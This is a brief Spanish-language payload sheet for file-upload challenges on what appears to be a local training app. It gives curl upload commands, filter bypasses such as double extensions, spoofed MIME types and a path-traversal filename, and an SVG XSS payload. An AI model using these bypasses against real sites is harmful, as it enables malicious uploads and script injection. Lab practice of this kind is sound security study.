# Payloads — file-upload

Genera los archivos en `recon/upload/`.
```bash
BASE=http://localhost:3000
printf 'prueba' > poc.txt
head -c 110000 /dev/zero > grande.pdf
curl -s -o /dev/null -w '%{http_code}\n' "$BASE/file-upload" -F 'file=@poc.txt'
curl -s -o /dev/null -w '%{http_code}\n' "$BASE/file-upload" -F 'file=@grande.pdf;type=application/pdf'
```
**Éxito:** 204 en ambos y retos "Upload Type" / "Upload Size" en `/api/challenges`.

## Variantes
| Técnica | Ejemplo |
|---|---|
| Doble extensión | `foto.jpg.html` |
| Mayúsculas | `poc.HtMl` |
| MIME falso | `-F 'file=@poc.html;type=image/png'` |
| Firma válida + otro contenido | `GIF89a` al inicio |
| Nombre con ruta | `;filename=../poc.txt` |

## SVG activo
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
```
Solo se ejecuta si se abre como documento, no dentro de `<img>`.

Fuentes: PortSwigger File upload, PayloadsAllTheThings (Upload Insecure Files).
